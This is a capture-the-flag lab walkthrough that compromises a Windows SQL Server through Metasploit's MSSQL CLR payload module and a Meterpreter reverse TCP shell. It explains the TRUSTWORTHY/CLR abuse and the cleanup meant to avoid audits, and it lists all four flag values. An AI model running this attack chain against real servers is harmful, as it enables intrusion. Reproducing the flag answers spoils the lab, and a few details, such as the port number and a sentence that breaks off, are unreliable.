<img width="940" height="480" alt="image" src="https://github.com/user-attachments/assets/0f76860f-bcfd-4e29-ae67-b204eb3ddf4a" /># Host & Network Penetration Testing: The Metasploit Framework CTF 1

**Tools:** Nmap, Metasploit Framework, mssql

---

## Step 1 - Recon with Nmap

```bash
nmap -sV -sC target.ine.local -O -oX scanresults
```

`O` attempts remote OS fingerprinting by analyzing subtle differences in how hosts's TCP/IP responds to a series of
crafted probe packets ans comparing the fingerprint against Nmap's OS database.

<img width="940" height="704" alt="image" src="https://github.com/user-attachments/assets/655700b6-3ae8-40af-a403-8e5edcf32de1" />
<img width="940" height="691" alt="image" src="https://github.com/user-attachments/assets/3cbaabbd-707d-43ba-93e2-b73898a533e3" />


**Why port 1443 is the obvious target:** SQL Server is one of the most common "Crown Jewel" services found expposed in
real enterprise network, and it has a long, well documented history of being left with weak or default credentials on
the built-in `sa` ("System administration") login. A holover from how SQL Server has historically been easy to stand up
quickly without someone hardening the authentication mode afterward. Combined wht 445/139 and 3389 all being visible,
this strongly resembles a typical Windows Server domain/workgroup member box. Exactly the kind of machine that commonly
hosts a database for some internal application.

## Step 2- Flag 1: Compromise MSSQL via Metasploit CLR payload exploit

> **Hint:** Gain access to the MSSQLSERVER account on the target machine to retrieve the first flag.

```
search mssql_clr_payload
set payload /windows/x64/meterpreter/reverse_tcp
setg rhosts target.ine.local
run
```

**Prerequisiste:** This module is \_post-authentication it rrequires already having valid server credentials with
`sysadmin` equicalent privileges. It abuses a legitimate, fully documented databse feauture once you already have
suffcient login rights.

**How it works:**

1. **Enable the `TRUSTWORTHY` databse property.** By default, a databse's `TRUSTWORTHY` bit ids `OFF` - This setting
   controls whether a SQL Server allows databse level code like (CLR assemblies ) to access resources outside the
   databse and run wiht elevated impersonation context. Flipping it `ON` is a one-line
   `ALTER DATABASE ... SET TRUSTWORTHY ON` command, something any `sysadmin` - level login is permitted to do.

2. **Enable CLR integration server-wide** via `sp_configure 'clr enbled', 1; RECONFIGURE;`. SQL Server's **CLR
   integration** feature allows database objects (stored, procedures, functions, triggers) to be implemnted as compiled
   **.NET assemblies** rather than T-SQL. A legitimate seature menat for complex business logic that's awkward to
   express in SQL. it is a disabled by default specifically _because_ of its power: once enabled, arbitrary .NET code
   can be registered and executed as a stored procedure.

3. **Upload a custom .NET assembly** containing the Meterpreter Stager shellcode, using
   ` CREATE ASSEMBLY ... FROM <binary bytes> WITH PERMISSION_SET = UNSAFE`. The `UNSAFE` permission set is what actually
   allows the assembly to call unmanaged/Native code (necessary to execute shellcode). This is itself gated behind the
   `TRUSTWORTHY` flag being on, which is precisely why Step 1 above is a prerequisiste for this step to succeed.

4. **Expose and execute a stored procedure** backed by that assembly
   (`CREATE PROCEDURE ... AS EXTERNAL NAME ...; EXEC...;`). WHen SQL Server executed this stored procedure, the code
   runs within the context of the **SQL Server service process** itself (`sqlservr.exe`). Meaning whatever OS-level
   privileges that service account has becomes the attacker's privileges. Databse service accounts are frequently
   over-provisioned with local admiistrative rights in real envinronments, which is why this technique often yields much
   more than "just database access".

5. **Clean up**, removing the stored procedure and assembly and restoring the original `TRUSTWORHTY`/CLR settings thus
   reducing the chance that a cursory audit of server configuratin notices anything changed.

<img width="940" height="480" alt="image" src="https://github.com/user-attachments/assets/43813151-2d7a-4d6b-9cf6-31d46c77c606" />


The `payload` chosen here means the compromised hosts initiates an _outbound_ TCP connection back to the attacker's
listener (port 444). This isi deliberately chosen over bind shell beacuse outbound connections are far less likely to be
blocked by firewalls/NAT than unsolicited inbound ones, since traffic looks like the server reaching out rather than
somethig reaching in.

Drop into a shell and read the root flag:

<img width="873" height="481" alt="image" src="https://github.com/user-attachments/assets/bc095b5c-c65f-4277-bdd4-9ed1b6687164" />

## Step 2 - Flag 2 : Windows configuration folder

> **Hint:** Locate the second flag within the Windows configuration folder.

<img width="940" height="762" alt="image" src="https://github.com/user-attachments/assets/e4e35d85-81d9-4e76-8971-2fd6ab780ff1" />


This directory is the on-disk backing store for the **SAM**, **SECURITY** , **SYSTEM**, **SOFTWARE**, and **DEFAULT**
registry hives.Its one of the single most sensitive locations on a Windows filesystem precisely because the SAM hive
contains every local account's NTLM password hash.

## Step 4 - Flag 3: Hidden in the system directory, uner `drivers\etc`

> **Hint:** The third flag is also hidden within the system directory. Find it to uncover a hint for accessing the final
> flag.

Searching recursively for `.txt` files under `System32` turns up a hint file alongside the usual Windows hosts/network
files:

<img width="940" height="618" alt="image" src="https://github.com/user-attachments/assets/6244dc1a-8ee8-4f89-b8d8-012072d5d0db" />


`s` Tells `dir` to recurse into every subdirectory beneath the given path, rather than listing only the immediate
directory.

`C\Windows\System32\drivers\etc\` is the real, well-known location of Windows actual `hosts` file and `network` file
(The equivalent od Linux's `/etc/hosts`).

Reading the hint file: 
<img width="940" height="627" alt="image" src="https://github.com/user-attachments/assets/d7bb4ab9-5992-448c-bdae-3f113f36e774" />


The filename

## Step 5 - Flag 4: Administrator's Desktop

> **Hint:** Investigate the Administrator directory to find the fourth flag.

The (deliberately misspelled) filename "Escalate Privilege To Get This Flag" is itself the clue, functioning as an
in-game hint: it tells the operator that Flag 4 cannot be reached from the current context. This makes sense
mechanically

<img width="940" height="620" alt="image" src="https://github.com/user-attachments/assets/78d77c46-6151-434d-91c2-212371872d25" />


`C:\Users\Administrator\` is, by default, inaccessible to any account other than Administrator or SYSTEM — NTFS
permissions on a user's profile folder restrict access to that user, local Administrators, and SYSTEM specifically,
which is why reaching this file is used as the lab's proof that the full escalation chain succeeded.

<img width="940" height="620" alt="image" src="https://github.com/user-attachments/assets/d6f15fb1-df69-43cb-94c7-416d1124cd6d" />


---

## Summary of Flags

| Flag | Value                              | Found via                                                                 |
| ---- | ---------------------------------- | ------------------------------------------------------------------------- |
| 1    | `8b843e30687c4798bdcbee63d9ee4242` | Meterpreter via `exploit/windows/mssql/mssql_clr_payload`, `C:\flag1.txt` |
| 2    | `40698a01831e4284892dc53c2d357477` | `C:\Windows\System32\config\flag2.txt`                                    |
| 3    | `a472b26f7c83415bb16bb3e931468609` | `C:\Windows\System32\drivers\etc\EscaltePrivilageToGetThisFlag.txt`       |
| 4    | `17f31ff1a1514aab89f2bd8c4267cf74` | `C:\Users\Administrator\Desktop\flag4.txt` (after privilege escalation)   |
